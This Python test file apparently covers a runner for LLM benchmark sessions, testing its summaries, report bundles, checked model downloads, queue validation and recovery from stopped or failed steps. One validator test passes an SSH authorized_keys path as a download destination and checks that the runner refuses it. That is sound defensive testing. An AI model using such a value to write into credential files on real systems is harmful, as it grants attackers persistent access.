        block = [line[4:] for line in said[said.index("[6/6] speed · speed-grid · FAILED (exit 2) · 38 min: the same command tries it again"):said.index("======== end")].splitlines()[1:]]
        table = next(n for n, line in enumerate(report) if line.lstrip().startswith("context"))
        self.assertEqual(block[:2], [report[2], report[3]])
        self.assertEqual(block[2:4], ["NOT SPEED EVIDENCE for this machine. The path worked; the times say little:", "  - another program used card 0 while this ran"])
        self.assertEqual(block[4:7], report[table:table + 3])
        self.assertIn("8,192        1   yes", block[5])
        self.assertEqual(block[7:10], ["Cells without a number, and what to know about the others:", "  32,768 x 4: did not fit: cudaMalloc failed: out of memory",
                                       "Full report: steps/%s/speed-grid-report.txt" % steps["speed"]["key"]])
        # It failed, so the end of its log follows, without the line that names the command.
        self.assertEqual(block[10:19], ["The end of logs/%s.log:" % steps["speed"]["key"]] + ["  | line %d" % number for number in range(32, 40)])

    def test_a_step_without_a_report_shows_the_end_of_its_log_and_never_more_than_a_few_dozen_lines(self):
        steps = self.recorded(EVERY_KIND, quick="done", pair="stopped", speed="failed")
        self.where.logs.mkdir()
        self.where.log(steps["speed"]).write_text("".join("line %d\n" % number for number in range(500)))
        pair = self.where.step(steps["pair"])
        pair.mkdir(parents=True)
        self.where.log(steps["pair"]).write_text("started two models\n")
        for name in ("a-standard", "b-standard"):
            (pair / (name + ".log")).write_text("".join("%s %d\n" % (name, number) for number in range(30)))
        said = self.call("summary")[1]
        self.assertIn("[1/6] quick · index · done · 38 min\n\n", said)  # a step that left no report has nothing to show
        speed = said[said.index("[6/6]"):said.index("======== end")].splitlines()
        self.assertEqual(speed[1:], ["    The end of logs/%s.log:" % steps["speed"]["key"]] + ["      | line %d" % number for number in range(486, 500)] + [""])
        pair_lines = said[said.index("[2/6] pair · index-batch · stopped · 38 min so far: the same command continues it"):said.index("[3/6]")].splitlines()
        self.assertEqual(len(pair_lines), 1 + 2 + 2 * 7 + 1)  # its own log, then the log of each model
        self.assertIn("      | b-standard 29", pair_lines)
        self.assertIn("[3/6] versus · compare · not run yet: after pair", said)
        with mock.patch.object(session, "MOST_LINES", 10):
            said = self.call("summary")[1]
        speed = said[said.index("[6/6]"):said.index("======== end")].splitlines()
        self.assertEqual((len(speed), speed[-2]), (12, "    ... 6 more lines, in the reports under steps/%s" % steps["speed"]["key"]))

    def test_summary_without_a_session_says_how_to_start_one(self):
        code, said = self.call("summary", steps=EVERY_KIND)
        self.assertEqual(code, 2)
        self.assertIn("No session has run in", said)


class BundleTests(Session):
    def names(self, private=False):
        with tarfile.open(self.where.bundle(private)) as bundle:
            return sorted(member.name for member in bundle.getmembers())

    def test_the_bundle_holds_every_report_and_no_model_server_tool_folder_or_private_log(self):
        code, said = self.call(steps=EVERY_KIND)
        self.assertEqual(code, 0)
        steps = {one["id"]: one for one in self.queue()["steps"]}
        quick = self.index_run(self.where.step(steps["quick"]) / "made", "spark-x2.6-4b-q4_k_m", {"ifbench": 15, "mmlu_pro": 21})
        for path in quick.iterdir():  # a real run's files, in the step's own folder
            path.rename(quick.parent / path.name)
        quick.rmdir()
        ladder, speed = self.where.step(steps["ladder"]), self.where.step(steps["speed"])
        for path, text in ((ladder / "runs/m-q8_0/ifbench-100-v1/report.json", "{}"), (ladder / "runs/m-q8_0/ifbench-100-v1/rescore.json", "{}"),
                           (ladder / "runs/m-q8_0/ifbench-100-v1/private/items.jsonl", "replies"), (ladder / "effects-run.json", "{}"), (ladder / "effects-report.html", "<p>"),
                           (speed / "cells/c8192-p1/report.json", "{}"), (speed / "cells/c8192-p1/private/server.log", "log"), (speed / "speed-grid-run.json", "{}"),
                           (speed / "cells/c8192-p1/harness.log", "another program's words"), (speed / "stray-model.gguf", "GGUF"), (speed / "llama-server", "ELF"),
                           (speed / "env/bin/python", "ELF"), (speed / "notes.txt", "not a report"),
                           # Whatever a file in a private folder or in a files folder is called, it stays.
                           (speed / "cells/c8192-p1/private/report.json", "{}"), (speed / "private/speed-grid-report.txt", "x"), (speed / "files/report.json", "{}")):
            path.parent.mkdir(parents=True, exist_ok=True)
            path.write_text(text)
        (speed / "report.json").symlink_to(self.where.files / "Model-Q8_0.gguf")  # a link is never followed
        said = self.call("summary")[1]
        self.assertRegex(said, r"Bundle    .*/session/session-bundle\.tar\.gz \(\d+(\.\d)? [KM]B\)\n$")
        names = self.names()
        top = "session-made-up/"
        self.assertTrue(all(name.startswith(top) for name in names))
        inside = {name[len(top):] for name in names}
        key = {name: "steps/%s/" % one["key"] for name, one in steps.items()}
        for name in ("queue.json", "state.json", "summary.txt", "SHA256SUMS",
                     key["quick"] + "index-report.json", key["quick"] + "index-report.txt", key["quick"] + "index-report.html", key["quick"] + "index-run.json",
                     key["quick"] + "runs/ifbench/report.json", key["quick"] + "runs/ifbench/rescore.json", key["quick"] + "runs/mmlu_pro/report.json",
                     key["pair"] + "spark-x2.6-4b-standard/index-report.txt", key["pair"] + "spark-x2.6-4b-standard.log",
                     key["versus"] + "compare.json", key["versus"] + "compare.html", key["versus"] + "compare.txt",
                     key["ladder"] + "effects-report.json", key["ladder"] + "effects-report.html", key["ladder"] + "effects-run.json",
                     key["ladder"] + "runs/m-q8_0/ifbench-100-v1/report.json", key["ladder"] + "runs/m-q8_0/ifbench-100-v1/rescore.json",
                     key["speed"] + "speed-grid-report.txt", key["speed"] + "speed-grid-run.json", key["speed"] + "cells/c8192-p1/report.json",
                     *("logs/%s.log" % one["key"] for one in steps.values())):
            self.assertIn(name, inside)
        for name in inside:
            self.assertNotIn("private", name)
            self.assertFalse(name.endswith((".gguf", "llama-server", "python", "notes.txt", "harness.log")) or name.startswith("files/") or "/files/" in name, name)
        self.assertEqual(len(inside), 35)  # the 30 above and five more of their kinds: the batch's other run, and each run's saved setup
        self.assertNotIn(key["speed"] + "report.json", inside)
        self.assertTrue((self.where.files / "Model-Q8_0.gguf").is_file())  # the model files are there, and stay there
        with tarfile.open(self.where.bundle()) as bundle:
            self.assertTrue(all(member.isfile() for member in bundle.getmembers()))
            sums = dict(reversed(line.split("  ")) for line in bundle.extractfile(top + "SHA256SUMS").read().decode().splitlines())
            self.assertEqual(set(sums), inside - {"SHA256SUMS"})
            self.assertEqual(json.loads(bundle.extractfile(top + "queue.json").read())["session"], "made-up")
            self.assertEqual(sums["summary.txt"], hashlib.sha256(self.where.summary.read_bytes()).hexdigest())
        # The reports in the bundle are enough to make the report again elsewhere: the index run reads nothing else.
        with tempfile.TemporaryDirectory() as elsewhere, tarfile.open(self.where.bundle()) as bundle:
            bundle.extractall(elsewhere, **({"filter": "data"} if hasattr(tarfile, "data_filter") else {}))
            out = io.StringIO()
            with redirect_stdout(out):
                self.assertEqual(index.main(["report", "--output", str(Path(elsewhere) / top / key["quick"])]), 0)
            self.assertIn("INDEX", out.getvalue())

    def test_the_private_logs_come_only_when_asked_for_and_models_never(self):
        self.call(steps=EVERY_KIND)
        speed = self.where.step(next(one for one in self.queue()["steps"] if one["id"] == "speed"))
        for path, text in ((speed / "cells/c1/private/server.log", "log"), (speed / "cells/c1/private/replies/items.jsonl", "replies"), (speed / "cells/c1/private/model.gguf", "GGUF")):
            path.parent.mkdir(parents=True, exist_ok=True)
            path.write_text(text)
        said = self.call("summary", "--with-private")[1]
        self.assertIn("session-bundle-with-private.tar.gz", said)
        self.assertIn("with the private logs: questions and replies are in it", said)
        names = self.names(private=True)
        self.assertTrue(any(name.endswith("cells/c1/private/server.log") for name in names) and any(name.endswith("private/replies/items.jsonl") for name in names))
        self.assertFalse(any(name.endswith(".gguf") for name in names))
        self.assertFalse(any("private" in name for name in self.names()))  # the plain bundle of the same session
        # A file that is too large for a bundle is named, not taken.
        (speed / "speed-grid-report.html").write_text("x" * 5000)
        with mock.patch.object(session, "MOST_BYTES", 4000):
            said = self.call("summary")[1]
        self.assertIn("Left out for their size: steps/%s/speed-grid-report.html" % speed.name, said)
        self.assertFalse(any(name.endswith("speed-grid-report.html") for name in self.names()))


class FetchTests(unittest.TestCase):
    def fetch(self, **change):
        words = {"--url": Q8["url"], "--sha256": Q8["sha256"], "--bytes": "4000", "--to": "/session/files/Model-Q8_0.gguf", **change}
        out = io.StringIO()
        with redirect_stdout(out), mock.patch.object(index, "fetch") as fetched:
            code = session.main(["fetch-file", *(word for pair in words.items() for word in pair)])
        return code, out.getvalue(), fetched

    def test_a_file_is_fetched_by_the_index_runs_own_checked_download(self):
        code, said, fetched = self.fetch()
        self.assertEqual(code, 0)
        self.assertEqual(fetched.call_args[0][:4], (Q8["url"], Path("/session/files/Model-Q8_0.gguf").resolve(), "a" * 64, 4000))
        self.assertIn("Model-Q8_0.gguf is here and is the file its sha256 names", said)
        with mock.patch.object(index, "fetch", side_effect=index.IndexError_("Model-Q8_0.gguf is not the pinned file; it was removed, run the command again")):
            out = io.StringIO()
            with redirect_stdout(out):
                self.assertEqual(session.main(["fetch-file", "--url", Q8["url"], "--sha256", "a" * 64, "--bytes", "4000", "--to", "/s/Model-Q8_0.gguf"]), 2)
            self.assertIn("fetch: Model-Q8_0.gguf is not the pinned file", out.getvalue())
        with mock.patch.object(index, "fetch", side_effect=KeyboardInterrupt):
            with redirect_stdout(io.StringIO()):
                self.assertEqual(session.main(["fetch-file", "--url", Q8["url"], "--sha256", "a" * 64, "--bytes", "4000", "--to", "/s/Model-Q8_0.gguf"]), 3)

    def test_it_fetches_nothing_from_elsewhere_and_writes_nothing_but_a_model_file(self):
        for change in ({"--url": "https://example.com/Model-Q8_0.gguf"}, {"--url": "http://huggingface.co/a/Model-Q8_0.gguf"}, {"--sha256": "abc"},
                       {"--to": "/session/files/authorized_keys"}, {"--bytes": "0"}):
            code, said, fetched = self.fetch(**change)
            self.assertEqual((code, fetched.called), (2, False), change)
            self.assertIn("fetch: this takes", said)


class CommandTests(unittest.TestCase):
    def test_the_command_without_a_word_is_run(self):
        seen = []
        with mock.patch.object(session, "run", lambda args: seen.append(args) or 0), mock.patch.object(session, "plan", lambda args: seen.append(args) or 0):
            self.assertEqual((session.main([]), session.main(["--python", "/opt/python3.12"]), session.main(["plan"])), (0, 0, 0))
        self.assertEqual([args.command for args in seen], ["run", "run", "plan"])
        self.assertEqual((seen[0].queue, seen[0].folder, seen[1].python), (str(ROOT / "runtime/server_session/queue.json"), "~/infergrade-4090/session", "/opt/python3.12"))
        self.assertIsInstance(seen[0], argparse.Namespace)

    def test_times_and_sizes_are_written_for_a_reader(self):
        self.assertEqual([session.lasted(seconds) for seconds in (None, 42, 2280, 14760)], ["-", "42 s", "38 min", "4.1 h"])
        self.assertEqual([session.size_words(count) for count in (300, 212_000, 2_600_225_280)], ["1 KB", "0.2 MB", "2.6 GB"])
        self.assertEqual(session.tilde(Path.home() / "infergrade-4090/session"), "~/infergrade-4090/session")


class CandidateFiveChecks(made_index.WithCandidateFive, unittest.TestCase):
    """What the checks say of the index of candidate.5: a quick tier of four, programs that need a sandbox, and SciCode that is only shown.

    Each class that makes index runs names the definition it means, which is never edited (see test_capability_index.py).
    """

    def wants(self, **args):
        return session.asks(step("s", "index", model="spark-x2.6-4b", **args), index)

    def found(self, steps, **facts):
        with tempfile.TemporaryDirectory() as temporary:
            queue = session.load_queue(queue_file(temporary, steps))
            facts = {**GOOD, "wants": {one["id"]: session.asks(one, index) for one in queue["steps"]}, **facts}
            return session.checks(queue, session.Where("/data/session"), facts)

    def test_a_step_needs_a_sandbox_where_programs_are_tested_and_docker_only_for_what_is_shown(self):
        quick, full = self.wants(tier="quick"), self.wants(tier="full")
        self.assertEqual((quick["harnesses"], quick["docker"], quick["customer"], quick["programs"]),
                         ({"evalscope", "inspect"}, None, True, ("left out", "LiveCodeBench v6 is left out and coding is not measured")))
        self.assertEqual((full["docker"], full["docker_for_shown_only"]), (("left out", ["SciCode"]), True))
        self.assertEqual(self.wants(tier="quick", components=["ifbench", "livecodebench"])["programs"][0], "refused")  # asked for by name
        self.assertIsNone(self.wants(tier="quick", components=["ifbench"])["programs"])
        # Without Docker the full tier loses only what is shown beside the index, and the note says so.
        notes = [text for kind, text, _ in self.found([step("full", "index", model="spark-x2.6-4b", tier="full")], docker=False) if kind == "note"]
        self.assertEqual(notes, ["Docker is not running. SciCode is left out of step full. It is only shown beside the index, which does not need it."])
        self.assertEqual([text for kind, text, _ in self.found([step("quick", "index", model="spark-x2.6-4b")], docker=False) if kind != "ok"], [])

    def test_a_machine_without_a_sandbox_is_a_note_for_a_tier_and_a_stop_for_a_named_benchmark(self):
        why = "LiveCodeBench's sandbox is a container here, and it is not prepared"
        steps = [step("quick", "index", model="spark-x2.6-4b"), step("named", "index", model="spark-x2.6-4b", components=["livecodebench"]),
                 step("none", "index", model="spark-x2.6-4b", components=["ifbench"])]
        with tempfile.TemporaryDirectory() as temporary:
            queue, where = session.load_queue(queue_file(temporary, steps)), session.Where(Path(temporary) / "s")
            looked = []
            with mock.patch.object(index, "accelerator", lambda: "cuda"), mock.patch.object(index.packet, "inventory", lambda kind: {"gpus": GOOD["gpus"], "os": "Ubuntu", "docker": False}), \
                    mock.patch.object(lane, "competing_benchmark", lambda: False), mock.patch.object(index, "customer_problem", lambda kind, model, shared=False: None), \
                    mock.patch.object(index, "harness_python_problem", lambda harnesses, requested, cache: None), \
                    mock.patch.object(index, "sandbox_problem", lambda cache: looked.append(cache) or why):
                facts = session.look(queue, where, {"steps": {}})
            self.assertEqual(looked, [lane.default_cache()] * 2)  # the step that tests no programs does not look for a sandbox
            said = "LiveCodeBench v6 is left out and coding is not measured in step %s: no sandbox for the programs that the model writes. " + why
            self.assertEqual(facts["sandbox"], [("left out", said % "quick"), ("refused", said % "named")])
            found = session.checks(queue, where, facts)
            self.assertIn(("note", said % "quick" + ".", "As it says. Nothing to do if an index without that benchmark is fine."), found)
            self.assertEqual([text for kind, text, _ in found if kind == "stop" and "sandbox" in text], [said % "named" + "."])
            self.assertFalse(where.folder.exists())

    def test_a_queue_that_names_a_benchmark_its_tier_does_not_ask_is_told_before_anything_runs(self):
        with tempfile.TemporaryDirectory() as temporary:
            queue = session.load_queue(queue_file(temporary, [
                step("a", "index", model="spark-x2.6-4b", components=["ifbench", "mrcr"]), step("b", "index", model="spark-x2.6-4b", tier="standard", components=["ifbench", "mrcr"]),
                step("c", "index-batch", models=["lfm3-1.7b", "spark-x2.6-4b"], tier="standard", components=["mmlu_pro"]),
                step("d", "index", model="spark-x2.6-4b", components=["bfcl"], tool_use_diagnostic=True, reply_limits={"mrcr": 4096})]))
        self.assertEqual(session.unknown_names(queue), ["step a: the quick tier does not ask mrcr. It asks: gpqa_diamond, ifbench, livecodebench, tau2_retail",
                                                        "step c: the standard tier does not ask mmlu_pro. It asks: gpqa_diamond, ifbench, mrcr, livecodebench, tau2_retail"])

    def script_refuses(self, one):
        """Whether the index run's own check of what to ask refuses this step, on a machine that has everything."""
        asked = []
        try:
            with mock.patch.object(index, "plan", side_effect=lambda args: asked.append(args) or 0), redirect_stderr(io.StringIO()):
                index.main(session.plan_commands(one, session.Where("/s"))[0][2:])
            with mock.patch.object(index, "docker_ready", lambda: True), mock.patch.object(index.platform, "system", lambda: "Linux"), mock.patch.object(index.platform, "machine", lambda: "x86_64"):
                index.chosen(asked[0])
        except (index.IndexError_, SystemExit) as error:
            return str(error) or True
        return False

    def test_a_benchmark_that_runs_only_with_its_own_option_gets_it_from_the_queue_and_the_check_agrees_with_the_script(self):
        every = {"components": ["ifbench", "automation_bench", "bfcl_single", "bfcl"], "automation_bench": 102, "bfcl_single_turn": True, "tool_use_diagnostic": True}
        steps = [step("a", "index", model="spark-x2.6-4b", components=["ifbench", "automation_bench"]), step("b", "index", model="spark-x2.6-4b", components=["bfcl_single"]),
                 step("c", "index", model="spark-x2.6-4b", automation_bench=12, components=["ifbench"]), step("d", "index", model="spark-x2.6-4b", automation_bench=50),
                 step("e", "index", model="spark-x2.6-4b", components=["terminal_bench", "bfcl"], tool_use_diagnostic=True),
                 step("f", "index", model="spark-x2.6-4b", **every), step("g", "index", model="spark-x2.6-4b", automation_bench=30, bfcl_single_turn=True),
                 step("h", "index", model="spark-x2.6-4b", tier="standard", terminal_bench="sample_12", components=["gpqa_diamond", "terminal_bench"]),
                 step("i", "index-batch", models=["lfm3-1.7b", "spark-x2.6-4b"], **every)]
        with tempfile.TemporaryDirectory() as temporary:
            queue, where = session.load_queue(queue_file(temporary, steps)), session.Where(Path(temporary) / "s")
        said = session.unknown_names(queue)
        self.assertEqual(said, [
            "step a: automation_bench runs only with \"automation_bench\" beside it, which is the script's --automation-bench TASKS",
            "step b: bfcl_single runs only with \"bfcl_single_turn\" beside it, which is the script's --bfcl-single-turn",
            "step c: automation_bench is given, but components leaves out automation_bench. Name it there too, or drop automation_bench",
            "step d: automation_bench takes one of: 12, 30, 102",
            "step e: terminal_bench runs only with \"terminal_bench\" beside it, which is the script's --terminal-bench TASKS"])
        # What the check passes, the script's own choice of what to ask passes, and what the check names, the script refuses.
        for one in queue["steps"][:8]:
            self.assertEqual(bool(self.script_refuses(one)), any(line.startswith("step %s:" % one["id"]) for line in said), one["id"])
        self.assertIn("automation_bench runs only with --automation-bench TASKS", self.script_refuses(queue["steps"][0]))
        # The options reach the script, the index run's and the batch's, and the plan.
        run, batch = (session.commands_for(queue["steps"][place], where, queue)[-1] for place in (5, 8))
        for words in (run, batch, session.plan_commands(queue["steps"][5], where)[0]):
            self.assertEqual(words[words.index("--tool-use-diagnostic"):words.index("--tool-use-diagnostic") + 4], ["--tool-use-diagnostic", "--bfcl-single-turn", "--automation-bench", "102"])
        self.assertEqual(session.commands_for(queue["steps"][7], where, queue)[-1][2:10], ["run", "--model", "spark-x2.6-4b", "--tier", "standard", "--components", "gpqa_diamond,terminal_bench", "--terminal-bench"])
        with mock.patch.object(batch_script, "main", wraps=batch_script.main), mock.patch.object(batch_script.index, "accelerator", side_effect=index.IndexError_("as far as the parser")), \
                redirect_stderr(io.StringIO()):
            self.assertEqual(batch_script.main(batch[2:]), 2)  # the batch's parser takes every word, and stops at the first look at the machine
        # What such a step needs from the machine counts what the options bring: AutomationBench's tools are an environment of their own.
        wants = session.asks(queue["steps"][5], index)
        self.assertEqual(wants["harnesses"], {index.COMPONENTS[name]["harness"] for name in ("ifbench", "automation_bench", "bfcl_single", "bfcl")})
        self.assertIn(index.COMPONENTS["automation_bench"]["harness"], session.asks(queue["steps"][6], index)["harnesses"])
        self.assertEqual(session.asks(queue["steps"][7], index)["docker"], ("refused", ["Terminal-Bench"]))

    def test_terminal_bench_is_stopped_anywhere_but_on_linux(self):
        steps = [step("agent", "index", model="spark-x2.6-4b", terminal_bench="sample_12"), step("plain", "index", model="spark-x2.6-4b")]
        here = [text for kind, text, _ in self.found(steps, system=("Darwin", "arm64")) if kind == "stop"]
        self.assertEqual(here, ["Step agent asks Terminal-Bench, which needs Linux on x86_64: its task containers are built for it."])
        self.assertEqual([text for kind, text, _ in self.found(steps, system=("Linux", "x86_64")) if kind == "stop"], [])

    def test_the_first_queues_tools_are_counted_with_the_data_of_what_it_asks(self):
        with tempfile.TemporaryDirectory() as temporary, mock.patch.object(lane, "default_cache", lambda: Path(temporary) / "no-tools-yet"):
            found = session.needed(session.load_queue(session.QUEUE), session.Where(Path(temporary) / "s"), "cuda", ["0", "1"], True)
        # Three tool folders: the quick run's, and one for each of the two runs side by side. MRCR's conversations and LiveCodeBench's problems, and no SciCode.
        tools = next(line for line in found["lines"] if line[0] == "benchmark tools")
        self.assertEqual((round(tools[1] / 1e9, 6), tools[2]), (4.5, "to install: 3 tool folders of about 1.5 GB. Runs that share the machine each keep their own"))


class ReviewTests(Session):
    """What an independent review of the session found. Each test fails without its fix."""

    def stop_the_step_alone(self, name):
        """As `kill -INT <the step's process>` from another terminal: the step ends as stopped, and nobody asked the session to stop."""
        def go():
            begun = self.root / ("started-" + name)
            while not begun.exists():
                time.sleep(0.02)
            state = json.loads(self.where.state.read_text())
            os.kill(next(record["pid"] for record in state["steps"].values() if record.get("state") == "running" and record.get("pid")), signal.SIGINT)  # the stand-in this test started

        thread = threading.Thread(target=go)
        thread.start()
        return thread

    STEPS = [step("quick", "index", model="spark-x2.6-4b", tier="quick", cards="0"), step("speed", "speed-grid", needs=["quick"], model="spark-x2.6-4b", cards="0", quick=True),
             step("pair", "index-batch", models=["spark-x2.6-4b", "minicpm5-15b-a2.5b"], tier="standard"), step("versus", "compare", runs=["pair"])]

    def test_nothing_starts_while_it_waits_for_a_step_that_was_stopped(self):
        self.mark("slow-quick")
        thread = self.stop_the_step_alone("quick")
        code, said = self.call(steps=self.STEPS)
        thread.join()
        self.assertEqual((code, self.started()), (2, ["quick", "pair"]))  # the grid needs the quick run, which is not done; the rest does not wait for it
        self.assertEqual(self.states(), {"quick": "stopped", "speed": "waiting", "pair": "done", "versus": "done"})
        self.assertIn("[2/4] speed · speed-grid · not run yet: after quick", said)
        self.assertIn("Not done: quick (stopped), speed (not run yet).", said)
        # The same command continues the stopped step, and then what waited for it runs.
        self.mark("slow-quick", False)
        code, said = self.call()
        self.assertEqual((code, self.started()), (0, ["quick", "pair", "quick", "speed"]))

    def test_a_comparison_does_not_run_on_a_batch_that_was_stopped_on_its_second_try(self):
        code, said = self.call(steps=self.STEPS[2:])
        self.assertEqual((code, len(self.events("compare"))), (0, 1))
        state = json.loads(self.where.state.read_text())
        next(record for record in state["steps"].values() if record["id"] == "pair").update(state="failed", failures=1)  # as a batch that ended without a full index
        self.where.state.write_text(json.dumps(state))
        self.mark("slow-pair")
        thread = self.stop_the_step_alone("pair")
        code, said = self.call()
        thread.join()
        self.assertEqual((code, len(self.events("compare")), self.states()), (2, 1, {"pair": "stopped", "versus": "waiting"}))
        # The comparison of before is of runs that have run again. It is named, and its verdict is not shown as if it stood.
        block = said[said.rindex("[2/2] versus · compare · not run yet: after pair"):said.rindex("======== end")].splitlines()
        self.assertEqual(block[1:], ["    It finished before, and what it works from has run again since. What it found then is under steps/%s." % self.queue()["steps"][1]["key"], ""])
        self.mark("slow-pair", False)
        code, said = self.call()
        self.assertEqual((code, len(self.events("compare")), self.states()), (0, 2, {"pair": "done", "versus": "done"}))

    def test_a_finished_step_stays_done_whatever_becomes_of_a_step_it_needed(self):
        steps = [self.STEPS[0], self.STEPS[1], {**self.STEPS[2], "needs": ["quick"]}, self.STEPS[3]]
        self.assertEqual(self.call(steps=steps)[0], 0)
        # The queue changes only the quick run, and the new one fails. What needed the old one is done and stays so.
        changed = [step("quick", "index", model="spark-x2.6-4b", tier="quick", cards="0", seed=7), *steps[1:]]
        self.mark("refuse-quick")
        code, said = self.call(steps=changed)
        self.assertEqual((code, self.started()), (2, ["quick", "speed", "pair", "quick"]))
        self.assertEqual(self.states(), {"quick": "failed", "speed": "done", "pair": "done", "versus": "done"})
        self.assertIn("The session ended with 3 of 4 steps done. Not done: quick (failed).", said)
        self.assertIn("[3/4] pair · index-batch · done", said)
        # The same when the new one is stopped: nothing that is done starts a second time.
        self.mark("refuse-quick", False)
        self.mark("slow-quick")
        thread = self.stop_the_step_alone("quick")
        code, said = self.call()
        thread.join()
        self.assertEqual((code, self.started()[4:], self.states()), (2, ["quick"], {"quick": "stopped", "speed": "done", "pair": "done", "versus": "done"}))
        records = json.loads(self.where.state.read_text())["steps"]
        self.assertEqual([records[one["key"]]["tries"] for one in self.queue()["steps"]], [2, 1, 1, 1])
        # `needs` still says when a step may start: a step that has not run does not start while the one it needs is not done.
        self.mark("slow-quick", False)
        self.mark("refuse-quick")
        code, said = self.call(steps=changed + [step("after", "speed-grid", needs=["quick"], model="lfm3-1.7b")])
        self.assertEqual((code, self.started()[5:]), (2, ["quick"]))
        self.assertEqual((self.states()["quick"], self.states()["after"]), ("left", "blocked"))
        self.assertIn("[5/5] after · speed-grid · not run: needs quick, which failed", said)

    def test_an_error_of_the_command_itself_never_leaves_a_steps_process_at_work(self):
        queue_file(self.root, self.STEPS[:2])
        queue = self.queue()
        self.where.folder.mkdir()
        self.mark("slow-quick")
        record, seen = {}, []

        def disk_is_full():
            seen.append(record.get("pid"))
            if len(seen) == 2:  # the save right after the step's process began
                while not (self.root / "started-quick").exists():
                    time.sleep(0.02)
                raise OSError(errno.ENOSPC, "No space left on device")

        out = io.StringIO()
        with redirect_stdout(out):
            session.run_step(queue["steps"][0], self.where, queue, record, session.Stop(), disk_is_full)
        self.assertIsInstance(seen[1], int)
        self.assertEqual(session.command_of(seen[1]), "")  # the process is gone
        self.assertEqual([event["step"] for event in self.events("stopped")], ["quick"])  # and it was asked to stop in order, as Ctrl-C asks
        self.assertEqual((record["state"], record["exit_code"], record["pid"], record["failures"]), ("failed", 3, None, 1))
        self.assertEqual(record["problem"], "was stopped after an error of this command: [Errno 28] No space left on device")
        self.assertIn("stopping quick in order, after an error of this command. Its finished work is kept.", out.getvalue())

    def test_a_step_that_does_not_stop_when_asked_stays_on_record_as_running(self):
        queue_file(self.root, self.STEPS[:1])
        queue = self.queue()
        self.where.folder.mkdir()
        self.mark("deaf-quick")
        record, saves = {}, []

        def disk_is_full():
            saves.append(record.get("pid"))
            if len(saves) == 2:
                while not (self.root / "started-quick").exists():
                    time.sleep(0.02)
                raise OSError(errno.ENOSPC, "No space left on device")

        out, begun, real = io.StringIO(), [], subprocess.Popen
        with redirect_stdout(out), mock.patch.object(session, "LAST_WAIT", 0.3), \
                mock.patch.object(session.subprocess, "Popen", side_effect=lambda *words, **how: begun.append(real(*words, **how)) or begun[-1]):
            session.run_step(queue["steps"][0], self.where, queue, record, session.Stop(), disk_is_full)
        try:
            # It is on record with its process, so the check before the next session finds it and says how to stop it.
            self.assertEqual((record["state"], record["pid"], session.outlived(record)), ("running", saves[1], saves[1]))
            self.assertIn("quick did not stop within 0 minutes and is still at work as process %d." % saves[1], out.getvalue())
        finally:
            begun[0].terminate()  # the stand-in that this test started
            begun[0].wait()

    def test_a_state_that_cannot_be_saved_ends_the_session_with_its_step_stopped(self):
        self.mark("slow-quick")
        real, calls = session.write_json_atomic, []

        def full(path, payload, **how):
            calls.append(path)
            if len(calls) == 3:  # the session's first save, the step's first, and the one right after its process began
                while not (self.root / "started-quick").exists():
                    time.sleep(0.02)
                raise OSError(errno.ENOSPC, "No space left on device")
            return real(path, payload, **how)

        with mock.patch.object(session, "write_json_atomic", full):
            code, said = self.call(steps=self.STEPS[:2])
        self.assertEqual((code, self.started(), [event["step"] for event in self.events("stopped")]), (2, ["quick"], ["quick"]))
        self.assertIn("state.json cannot be written (No space left on device), so the session ends here: without it a finished step could run again. "
                      "Free some disk and type the command again", said)
        self.assertNotIn("Traceback", said)
        self.assertIs(signal.getsignal(signal.SIGINT), signal.default_int_handler)
        # What was saved before says that the step was running, by a process that is gone. The same command continues it.
        self.mark("slow-quick", False)
        code, said = self.call()
        self.assertEqual((code, self.started()), (0, ["quick", "quick", "speed"]))

    def test_a_comparison_that_refuses_leaves_no_verdict_of_an_earlier_try(self):
        self.mark("incomplete-pair")  # the batch ends without a full index, and is compared on what it has
        code, said = self.call(steps=self.STEPS[2:])
        versus = self.where.step(self.queue()["steps"][1])
        self.assertEqual((code, sorted(path.name for path in versus.iterdir())), (2, ["compare.html", "compare.json", "compare.txt"]))
        self.assertIn("->  no clear difference", said)
        # The batch is tried again, the comparison follows, and this time the script refuses.
        self.mark("incomplete-pair", False)
        self.mark("refuse-compare")
        code, said = self.call()
        self.assertEqual((code, self.states()), (2, {"pair": "done", "versus": "failed"}))
        self.assertEqual(sorted(path.name for path in versus.iterdir()), ["compare.txt"])
        block = said[said.rindex("[2/2] versus · compare · FAILED (exit 2)"):said.rindex("======== end")].splitlines()
        self.assertEqual(block[1:], ["    capability index: A and B are runs in another mode, so no question was asked in the same way", "    Full comparison: steps/%s/compare.txt" % versus.name, ""])
        with tarfile.open(self.where.bundle()) as bundle:
            self.assertEqual(sorted(name.rsplit("/", 1)[1] for name in bundle.getnames() if "/%s/" % versus.name in name), ["compare.txt"])
        # A comparison that cannot start for want of runs leaves nothing of an earlier try either.
        self.mark("refuse-compare", False)
        (versus / "compare.json").write_text("{}")
        for run in self.where.step(self.queue()["steps"][0]).glob("*/index-run.json"):
            run.unlink()
        code, said = self.call()
        self.assertEqual((code, list(versus.iterdir())), (2, []))
        self.assertIn("    Did not start: there are not two index runs to compare yet: pair left 0", said)

    def test_the_end_of_a_log_is_of_its_last_try(self):
        self.where.logs.mkdir(parents=True)
        log = self.where.logs / "x.log"
        log.write_text("\n== 2026-12-24 10:00:00, try 1: fetch\nfetched\n\n== 2026-12-24 10:00:01, try 1: run\nthe first try's verdict\n"
                       "\n== 2026-12-24 11:00:00, try 2: fetch\nfetched again\n\n== 2026-12-24 11:00:01, try 2: run\nrefused\n")
        self.assertEqual(session.last_lines(log, 8), ["fetched again", "refused"])
        log.write_text("a batch's own log has no such lines\nand is shown whole\n")
        self.assertEqual(session.last_lines(log, 8), ["a batch's own log has no such lines", "and is shown whole"])

    def test_a_bundle_or_a_summary_that_cannot_be_written_does_not_end_the_session(self):
        real = tarfile.TarFile.addfile

        def full(bundle, info, fileobj=None):
            if info.name.endswith("SHA256SUMS"):
                raise OSError(errno.ENOSPC, "No space left on device")
            return real(bundle, info, fileobj)

        with mock.patch.object(tarfile.TarFile, "addfile", full):
            code, said = self.call(steps=EVERY_KIND)
        self.assertEqual((code, self.started()), (0, ["quick", "pair", "ladder", "speed"]))
        self.assertEqual(said.count("Bundle    could not be written (No space left on device). The reports themselves are under"), 7)  # after each step and at the end
        self.assertEqual(sorted(path.name for path in self.where.folder.iterdir()), [".session.lock", "files", "logs", "state.json", "steps", "summary.txt"])  # no half a bundle
        self.assertIn("The session is complete: all 6 steps are done.", said)
        with mock.patch.object(Path, "write_text", side_effect=OSError(errno.ENOSPC, "No space left on device")):
            code, said = self.call("summary")
        self.assertEqual(code, 0)
